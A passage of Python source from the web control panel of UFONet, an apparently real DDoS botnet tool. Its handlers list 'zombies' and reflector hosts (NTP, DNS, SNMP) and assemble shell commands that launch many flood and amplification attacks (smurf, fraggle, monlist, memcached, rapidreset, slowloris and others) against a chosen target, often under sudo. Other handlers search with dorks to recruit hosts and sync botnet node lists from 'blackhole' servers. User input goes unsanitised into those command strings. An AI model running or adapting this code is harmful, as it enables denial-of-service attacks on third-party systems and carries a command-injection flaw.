           changelog = f.read()
           f.close()
           self.pages["/cmd_view_changelog"] = "</center><pre>"+str(changelog)+"<br /><br/>"
        if page == "/cmd_list_army":
            self.pages["/cmd_list_army"] = "<pre><h1>Total Botnet = "+self.total_botnet+"</h1><table cellpadding='10' cellspacing='10' border='1'><tr><td>UCAVs:</td><td>"+self.num_ucavs+"</td><td>Aliens:</td><td>"+self.num_aliens+"</td></tr><tr><td>Droids:</td><td>"+self.num_droids+"</td><td>Zombies:</td><td>"+self.num_zombies+"</td></tr><tr><td>XML-RPCs:</td><td>"+self.num_rpcs+" </td><td>NTPs:</td><td>"+self.num_ntps+"</td></tr><tr><td>DNSs:</td><td>"+self.num_dnss+"</td><td>SNMPs:</td><td>"+self.num_snmps+"</td></tr></table> <hr><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>UCAVs:</u> <b>"+self.num_ucavs+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.ucavs_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_ucavs)+"</td><td></h3>"+'\n'.join(self.ucavs)+"</td></tr></table><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>Aliens:</u> <b>"+self.num_aliens+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.aliens_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_aliens)+"</td><td></h3>"+'\n'.join(self.aliens)+"</td></tr></table><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>Droids:</u> <b>"+self.num_droids+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.droids_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_droids)+"</td><td></h3>"+'\n'.join(self.droids)+"</td></tr></table><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>Zombies:</u> <b>"+self.num_zombies+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.zombies_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_zombies)+"</td><td></h3>"+'\n'.join(self.zombies)+"</td></tr></table><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>XML-RPCs:</u> <b>"+self.num_rpcs+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.rpcs_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_rpcs)+"</td><td></h3>"+'\n'.join(self.rpcs)+"</td></tr></table><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>NTPs:</u> <b>"+self.num_ntps+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.ntps_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_ntps)+"</td><td></h3>"+'\n'.join(self.ntps)+"</td></tr></table><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>DNSs:</u> <b>"+self.num_dnss+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.dnss_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_dnss)+"</td><td></h3>"+'\n'.join(self.dnss)+"</td></tr></table><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>SNMPs:</u> <b>"+self.num_snmps+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.snmps_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_snmps)+"</td><td></h3>"+'\n'.join(self.snmps)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_nodes":
            self.dec_list_blackholes = []
            self.decrypted_blackholes = []
            for blackholes_text in self.list_blackholes:
                self.decrypt(crypto_key, blackholes_text)
                if self.decryptedtext:
                    if self.decryptedtext not in self.dec_list_blackholes:
                        self.dec_list_blackholes.append(self.decryptedtext)
                    else:
                        return
                self.decryptedtext = "" # clean decryptedtext buffer
            num_blackholes = 0 # blackholes nodes counter
            for b in self.dec_list_blackholes:
                s = b.rsplit(blackhole_sep, 1)[0]
                ip_b = str(s.rsplit(blackhole_sep, 1)[0].rsplit(":", 1)[1])
                if ip_b not in self.decrypted_blackholes:
                    self.decrypted_blackholes.append(ip_b)
                    num_blackholes = num_blackholes + 1
            self.decrypted_globalnet = []
            with open(self.globalnet_file) as f:
                ls = f.read().splitlines()
            f.close()
            num_globalnet = 0 # globalnet nodes counter
            for j in ls:
                if globalnet_msg_sep in j:
                    m = j.split(globalnet_msg_sep)
                    globalnet_ip = m[3] # ip
                    self.decrypt(crypto_key, globalnet_ip)
                    if self.decryptedtext:
                        ip_g = self.decryptedtext
                        if ip_g not in self.decrypted_globalnet:
                            self.decrypted_globalnet.append(ip_g)
                            num_globalnet = num_globalnet + 1
                    self.decryptedtext = "" # clean decryptedtext buffer
            if num_blackholes == 0:
                ip_b = "-"
            if num_globalnet == 0:
                ip_g = "-"
            total_nodes = str(num_blackholes + num_globalnet)
            linked_blackholes = ['<a href="http://' + ip + '" target="_blank">' + ip + '</a>' for ip in self.decrypted_blackholes]
            self.pages["/cmd_list_nodes"] = "<pre><h1>Total Nodes = "+str(total_nodes)+"</h1><br /><div id='infovis'></div><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u style=\"text-decoration: underline red;\"><a href='/radar' target='_blank'>GLOBAL.RADAR:</a></u> <b>"+str(num_globalnet)+"</b></td><td><h3><u style=\"text-decoration: underline red;\"><a href='/blackholes' target='_blank'>SHIP.WARPS:</a></u> <b>"+str(num_blackholes)+"</b></td></tr><tr><td></h3>"+'\n'.join(self.decrypted_globalnet)+"</td><td></h3>"+'\n'.join(linked_blackholes)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_zombies":
            self.pages["/cmd_list_zombies"] = "<pre><h1>Total Zombies = "+self.num_zombies+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>Zombies:</u> <b>"+self.num_zombies+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.zombies_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_zombies)+"</td><td></h3>"+'\n'.join(self.zombies)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_aliens":
            self.pages["/cmd_list_aliens"] = "<pre><h1>Total Aliens = "+self.num_aliens+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>Aliens:</u> <b>"+self.num_aliens+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.aliens_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_aliens)+"</td><td></h3>"+'\n'.join(self.aliens)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_droids":
            self.pages["/cmd_list_droids"] = "<pre><h1>Total Droids = "+self.num_droids+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>Droids:</u> <b>"+self.num_droids+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.droids_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_droids)+"</td><td></h3>"+'\n'.join(self.droids)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_ucavs":
            self.pages["/cmd_list_ucavs"] = "<pre><h1>Total UCAVs = "+self.num_ucavs+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>UCAVs:</u> <b>"+self.num_ucavs+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.ucavs_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_ucavs)+"</td><td></h3>"+'\n'.join(self.ucavs)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_rpcs":
            self.pages["/cmd_list_rpcs"] = "<pre><h1>Total XML-RPCs = "+self.num_rpcs+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>XML-RPCs:</u> <b>"+self.num_rpcs+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.rpcs_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_rpcs)+"</td><td></h3>"+'\n'.join(self.rpcs)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_ntps":
            self.pages["/cmd_list_ntps"] = "<pre><h1>Total NTPs = "+self.num_ntps+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>NTPs:</u> <b>"+self.num_ntps+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.ntps_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_ntps)+"</td><td></h3>"+'\n'.join(self.ntps)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_dnss":
            self.pages["/cmd_list_dnss"] = "<pre><h1>Total DNSs = "+self.num_dnss+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>DNSs:</u> <b>"+self.num_dnss+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.dnss_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_dnss)+"</td><td></h3>"+'\n'.join(self.dnss)+"</td></tr></table><br /><br/>"
        if page == "/cmd_list_snmps":
            self.pages["/cmd_list_snmps"] = "<pre><h1>Total SNMPs = "+self.num_snmps+"</h1><br /><table border='1' cellpadding='10' cellspacing='10'><tr><td><h3><u>SNMPs:</u> <b>"+self.num_snmps+"</b></td><td>Last update: <u>"+time.ctime(os.path.getctime(self.snmps_file))+"</u></td></tr><tr><td>"+'\n'.join(self.list_snmps)+"</td><td></h3>"+'\n'.join(self.snmps)+"</td></tr></table><br /><br/>"
        if page == "/cmd_view_army":
            if pGet=={}:
                self.pages["/cmd_view_army"] = self.html_army_map()
        if page == "/cmd_view_attack":
            if 'target' in pGet:
                self.pages["/cmd_view_attack"] = self.html_army_map(pGet['target'])
        if page == "/cmd_test_army":
            self.pages["/cmd_test_army"] = "<pre>Waiting for testing results...</pre>"
            runcmd = "("+python_version+" -i ufonet -t " + self.zombies_file + " " + cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_test_all":
            self.pages["/cmd_test_all"] = "<pre>Waiting for testing results...</pre>"
            runcmd = "("+python_version+" -i ufonet --test-all " + cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_test_offline":
            self.pages["/cmd_test_offline"] = "<pre>Waiting for testing results...</pre>"
            runcmd = "("+python_version+" -i ufonet --test-offline " + cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_attack_me":
            self.pages["/cmd_attack_me"] = "<pre>Waiting for 'attack-me' results...</pre>"
            runcmd = "("+python_version+" -i ufonet --attack-me " + cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_download_nodes":
            self.pages["/cmd_download_nodes"] = "<pre>Waiting for nodes downloading results...</pre>"
            runcmd = "("+python_version+" -i ufonet --download-nodes "+ cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_download_nodes_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_download_nodes_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_attack_me_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_attack_me_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_download_botnet_ip":
            blackhole = pGet["blackhole"]
            blackhole=urllib.parse.unquote(blackhole)
            self.pages["/cmd_download_botnet_ip"] = "<pre>Waiting for downloading results...</pre>"
            runcmd = "("+python_version+" -i ufonet --down-from '"+blackhole+"' "+ cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_download_botnet_ip_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_download_botnet_ip_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_upload_botnet_ip":
            blackhole = pGet["blackhole"]
            blackhole=urllib.parse.unquote(blackhole)
            self.pages["/cmd_upload_botnet_ip"] = "<pre>Waiting for uploading results...</pre>"
            runcmd = "("+python_version+" -i ufonet --up-to '"+blackhole+"' "+ cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_upload_botnet_ip_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_upload_botnet_ip_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_test_army_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close() 
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_test_army_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_test_all_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_test_all_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_test_offline_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_test_offline_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_test_rpcs":
            self.pages["/cmd_test_rpcs"] = "<pre>Waiting for XML-RPC testing results...</pre>"
            runcmd = "("+python_version+" -i ufonet --test-rpc " + cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_test_rpcs_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_test_rpcs_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_attack":
            self.pages["/cmd_attack"] = "<pre>Waiting for attacking results...</pre>"
            cmd = ""
            flag_ufosyn = None
            flag_spray = None
            flag_smurf = None
            flag_xmas = None
            flag_nuke = None
            flag_tachyon = None
            flag_monlist = None
            flag_fraggle = None
            flag_sniper = None
            flag_ufoack = None
            flag_uforst = None
            flag_droper = None
            flag_overlap = None
            flag_pinger = None
            flag_ufoudp = None
            target = pGet["target"].replace(" ","/")
            target=urllib.parse.unquote(target)
            mod_only = pGet.get("mod_only", "off") == "on"
            if mod_only:
                nonroot_cmd = "("+python_version+" -i ufonet -m '"+target+"' "
                root_cmd = "(sudo "+python_version+" -i ufonet -m '"+target+"' "
            else:
                nonroot_cmd = "("+python_version+" -i ufonet -a '"+target+"' -b '"+pGet["path"]+"' -r '"+pGet["rounds"]+"' "
                root_cmd = "(sudo "+python_version+" -i ufonet -a '"+target+"' -b '"+pGet["path"]+"' -r '"+pGet["rounds"]+"' "
            end_cmd = ""+cmd_options + "|tee /tmp/out) &"
            if pGet["dbstress"]:
                cmd += "--db '" +str(pGet["dbstress"])+ "' "
            if pGet["loic"]:
                cmd += "--loic '" +str(pGet["loic"])+ "' "
            if pGet["loris"]:
                cmd += "--loris '" +str(pGet["loris"])+ "' "
            if pGet["ufosyn"]:
                cmd += "--ufosyn '" +str(pGet["ufosyn"])+ "' "
                flag_ufosyn = True
            if pGet["spray"]:
                cmd += "--spray '" +str(pGet["spray"])+ "' "
                flag_spray = True
            if pGet["smurf"]:
                cmd += "--smurf '" +str(pGet["smurf"])+ "' "
                flag_smurf = True
            if pGet["xmas"]:
                cmd += "--xmas '" +str(pGet["xmas"])+ "' "
                flag_xmas = True
            if pGet["nuke"]:
                cmd += "--nuke '" +str(pGet["nuke"])+ "' "
                flag_nuke = True
            if pGet["tachyon"]:
                cmd += "--tachyon '" +str(pGet["tachyon"])+ "' "
                flag_tachyon = True
            if pGet["monlist"]:
                cmd += "--monlist '" +str(pGet["monlist"])+ "' "
                flag_monlist = True
            if pGet["fraggle"]:
                cmd += "--fraggle '" +str(pGet["fraggle"])+ "' "
                flag_fraggle = True
            if pGet["sniper"]:
                cmd += "--sniper '" +str(pGet["sniper"])+ "' "
                flag_sniper = True
            if pGet["ufoack"]:
                cmd += "--ufoack '" +str(pGet["ufoack"])+ "' "
                flag_ufoack = True
            if pGet["uforst"]:
                cmd += "--uforst '" +str(pGet["uforst"])+ "' "
                flag_uforst = True
            if pGet["droper"]:
                cmd += "--droper '" +str(pGet["droper"])+ "' "
                flag_droper = True
            if pGet["overlap"]:
                cmd += "--overlap '" +str(pGet["overlap"])+ "' "
                flag_overlap = True
            if pGet["pinger"]:
                cmd += "--pinger '" +str(pGet["pinger"])+ "' "
                flag_pinger = True
            if pGet["ufoudp"]:
                cmd += "--ufoudp '" +str(pGet["ufoudp"])+ "' "
                flag_ufoudp = True
            flag_newmod = False
            for _m in ("memcached","chargen","cldap","ssdp","qotd","tftp","wsdisco","coap","mssql","arms","plex","netbios","ripv1","middlebox","rapidreset","slowread","finflood"):
                if pGet.get(_m):
                    cmd += "--"+_m+" '"+str(pGet[_m])+"' "
                    flag_newmod = True
            if pGet.get("goldeneye"):
                cmd += "--goldeneye '"+str(pGet["goldeneye"])+"' "
            need_root = any([flag_ufosyn, flag_spray, flag_smurf, flag_xmas, flag_nuke, flag_tachyon, flag_monlist, flag_fraggle, flag_sniper, flag_ufoack, flag_uforst, flag_droper, flag_overlap, flag_pinger, flag_ufoudp, flag_newmod])
            cmd = (root_cmd if need_root else nonroot_cmd) + cmd
            runcmd = cmd + end_cmd
        if page == "/cmd_attack_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close() 
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_attack_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_inspect":
            self.pages["/cmd_inspect"] = "<pre>Waiting for inspecting results...</pre>"
            target = pGet["target"]
            target=urllib.parse.unquote(target) 
            runcmd = "("+python_version+" -i ufonet -i '"+target+"' "+ cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_inspect_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_inspect_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_abduction":
            self.pages["/cmd_abduction"] = "<pre>Waiting for abduction results...</pre>"
            target = pGet["target"]
            target=urllib.parse.unquote(target)
            runcmd = "("+python_version+" -i ufonet -x '"+target+"' "+ cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_abduction_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_abduction_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_search":
            self.pages["/cmd_search"] = "<pre>Waiting for search engines results...</pre>"
            if pGet["dork_list"] == "on": # search using dork list (file: dorks.txt)
                if pGet["all_engines"] == "on": # search using all search engines (and exclude those set by the user)
                    if pGet["exclude_engines"]:
                        runcmd = "("+python_version+" -i ufonet --sd 'botnet/dorks.txt' --sa --sax '"+pGet["exclude_engines"]+"' " + cmd_options + "|tee /tmp/out) &"
                    else:
                        runcmd = "("+python_version+" -i ufonet --sd 'botnet/dorks.txt' --sa " + cmd_options + "|tee /tmp/out) &"
                else: # search using a search engine
                    runcmd = "("+python_version+" -i ufonet --sd 'botnet/dorks.txt' --se '"+pGet["s_engine"]+"' " + cmd_options + "|tee /tmp/out) &"
            else: # search using a pattern
                if pGet["autosearch"] == "on": # search using auto-search mod
                    runcmd = "("+python_version+" -i ufonet --auto-search " + cmd_options + "|tee /tmp/out) &"
                else:
                    if pGet["all_engines"] == "on": # search using all search engines
                        if pGet["exclude_engines"]:
                            runcmd = "("+python_version+" -i ufonet -s '"+pGet["dork"]+"' --sa --sax '"+pGet["exclude_engines"]+"' " + cmd_options + "|tee /tmp/out) &"
                        else:
                            runcmd = "("+python_version+" -i ufonet -s '"+pGet["dork"]+"' --sa " + cmd_options + "|tee /tmp/out) &"
                    else: # search using a search engine
                        runcmd = "("+python_version+" -i ufonet -s '"+pGet["dork"]+"' --se '"+pGet["s_engine"]+"' " + cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_search_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_search_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_refresh_blackholes":
            self.pages["/cmd_refresh_blackholes"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["blackholes_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                blackholes = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/nodes.txt').read().decode('utf-8')
                f = open(self.blackholes, "w") # write updates to nodes
                f.write(blackholes)
                f.close()
                self.blackholes_text = blackholes
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                blackholes = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of blackholes list (nodes.txt). -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(blackholes))
            f.write(end_mark)
            f.close()
        if page == "/cmd_refresh_blackholes_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_refresh_blackholes_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_refresh_news":
            self.pages["/cmd_refresh_news"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["news_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                news = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/news.txt').read().decode('utf-8')
                f = open(self.news, "w") # write updates to news.txt
                f.write(news)
                f.close()
                self.news_text = news
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                news = "[Error] [AI] Something wrong downloading. Try it again or using another source....\n"
            end_mark = "\n[Info] [AI] End of news feed. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(news))
            f.write(end_mark)
            f.close()
        if page == "/cmd_refresh_news_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_refresh_news_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_refresh_tv":
            self.pages["/cmd_refresh_tv"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["tv_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                tv = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/tv.txt').read().decode('utf-8')
                f = open(self.tv, "w") # write updates to tv.txt
                f.write(tv)
                f.close()
                self.tv_text = tv
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                tv = "[Error] [AI] Something wrong downloading. Try it again or using another source....\n"
            end_mark = "\n[Info] [AI] End of TV feed. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(tv))
            f.write(end_mark)
            f.close()
        if page == "/cmd_refresh_tv_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_refresh_tv_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_sync_wargames":
            self.pages["/cmd_sync_wargames"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["wargames_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                wargames = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/wargames.txt').read().decode('utf-8')
                f = open(self.wargames_file, "w") # write updates to wargames.txt
                f.write(wargames)
                f.close()
                self.wargames_text = wargames
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                wargames = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(wargames))
            f.write(end_mark)
            f.close()
        if page == "/cmd_sync_wargames_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                stream = f.read()
                stream = re.sub("(.{100})", "\\1\n", stream, 0, re.DOTALL) # regex magics! (set visual stream to 100 chars after \n)
                self.pages["/cmd_sync_wargames_update"] = "<pre>"+stream+"<pre>"
        if page == "/cmd_sync_links":
            self.pages["/cmd_sync_links"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["link_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                links = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/links.txt').read().decode('utf-8')
                f = open(self.links_file, "w") # write updates to links.txt
                f.write(links)
                f.close()
                self.links_text = links
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                links = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(links))
            f.write(end_mark)
            f.close()
        if page == "/cmd_sync_links_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                stream = f.read()
                stream = re.sub("(.{100})", "\\1\n", stream, 0, re.DOTALL) # regex magics! (set visual stream to 100 chars after \n)
                self.pages["/cmd_sync_links_update"] = "<pre>"+stream+"<pre>"
        if page == "/cmd_sync_globalnet":
            self.pages["/cmd_sync_globalnet"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["globalnet_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                globalnet = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/globalnet.txt').read().decode('utf-8')
                f = open(self.globalnet_file, "w") # write updates to globalnet.txt
                f.write(globalnet)
                f.close()
                self.globalnet_text = globalnet
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                globalnet = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(globalnet))
            f.write(end_mark)
            f.close()
        if page == "/cmd_sync_globalnet_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                stream = f.read()
                stream = re.sub("(.{100})", "\\1\n", stream, 0, re.DOTALL) # regex magics! (set visual stream to 100 chars after \n)
                self.pages["/cmd_sync_globalnet_update"] = "<pre>"+stream+"<pre>"
        if page == "/cmd_sync_streams":
            self.pages["/cmd_sync_streams"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["stream_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                streams = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/streams.txt').read().decode('utf-8')
                f = open(self.streams_file, "w") # write updates to streams.txt
                f.write(streams)
                f.close()
                self.streams_text = streams
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                streams = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(streams))
            f.write(end_mark)
            f.close()
        if page == "/cmd_sync_streams_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                stream = f.read()
                stream = re.sub("(.{100})", "\\1\n", stream, 0, re.DOTALL) # regex magics! (set visual stream to 100 chars after \n)
                self.pages["/cmd_sync_streams_update"] = "<pre>"+stream+"<pre>"
        if page == "/cmd_refresh_missions":
            self.pages["/cmd_refresh_missions"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["missions_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                missions = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/missions.txt').read().decode('utf-8')
                f = open(self.missions, "w") # write updates to missions.txt
                f.write(missions)
                f.close()
                self.missions_text = missions
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                missions = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of missions feed. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(missions))
            f.write(end_mark)
            f.close()
        if page == "/cmd_refresh_missions_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_refresh_missions_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_refresh_ranking":
            self.pages["/cmd_refresh_ranking"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            ranking_ip = pGet["ranking_source"]
            ranking_ip = urllib.parse.unquote(ranking_ip)
            try:
                ranking = urllib.request.urlopen('http://'+ranking_ip+'/ufonet/grid.txt').read().decode('utf-8')
                f = open(self.grid_file, "w") # write updates to grid.txt
                f.write(ranking)
                f.close()
                self.ranking_text = ranking
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                ranking = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of ranking feed. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(ranking))
            f.write(end_mark)
            f.close()
        if page == "/cmd_refresh_ranking_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_refresh_ranking_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_sync_grid":
            self.pages["/cmd_sync_grid"] = "<pre>Waiting for 'blackhole' reply...</pre>"
